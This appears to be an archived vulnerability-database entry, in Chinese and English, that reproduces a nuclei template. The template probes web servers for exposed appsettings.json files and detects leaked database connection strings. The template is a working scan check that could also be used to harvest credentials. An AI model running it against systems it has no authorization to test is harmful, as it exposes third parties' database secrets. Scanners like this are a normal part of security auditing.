---
title: 'appsettings-file-disclosure: Application Setting file disclosure'
cve: ''
severity: 高危
type: ''
vendor: ''
product: appsettings-file-disclosure
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/appsettings-file-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/P979HPfncI2NVjQASIEksMgoCjHnSunnjop4MCuVYFs3M2Zjkot-hPRoKTOZXnoaX4mrKm9lfK9MPzsFw6ZS68j7x95MxMjB2Tg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/appsettings-file-disclosure.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/8652
- https://github.com/projectdiscovery/nuclei-templates/issues/15093
- https://www.scribd.com/document/750003702/nykaa
- https://nuclei-templates.com/vulnerability/dast/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.0.7
---

# appsettings-file-disclosure: Application Setting file disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/P979HPfncI2NVjQASIEksMgoCjHnSunnjop4MCuVYFs3M2Zjkot-hPRoKTOZXnoaX4mrKm9lfK9MPzsFw6ZS68j7x95MxMjB2Tg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：appsettings-file-disclosure
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

appsetting.json file discloses the DB connection strings containing sensitive information.

## PoC

```yaml
id: appsettings-file-disclosure

info:
  name: Application Setting file disclosure
  author: DhiyaneshDK,tess
  severity: high
  description: |
    appsetting.json file discloses the DB connection strings containing sensitive information.
  reference:
    - https://twitter.com/hacker_/status/1518003548855930882?s=20&t=BVauK0yUjVl5yL7rwy0Eag
  metadata:
    verified: true
    max-request: 2
  tags: exposure,files,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/appsettings.json"
      - "{{BaseURL}}/appsettings.Production.json"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "ConnectionStrings"

      - type: word
        part: header
        words:
          - "application/json"

      - type: status
        status:
          - 200
# digest: 490a004630440220683afd578f2d57d4f8c00c01239a63bda91c7d05e7f7eeb534f13b9f745fb9ec0220146fb47f59ec5f3e9eaf05e393e9e1cc532f78e20801869b29159d45083428c1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_appsettings-file-disclosure-application-setting-file-disclosure.yaml`](../../pocs/2025/2025_appsettings-file-disclosure-application-setting-file-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/appsettings-file-disclosure.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/8652
- https://github.com/projectdiscovery/nuclei-templates/issues/15093
- https://www.scribd.com/document/750003702/nykaa
- https://nuclei-templates.com/vulnerability/dast/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.0.7
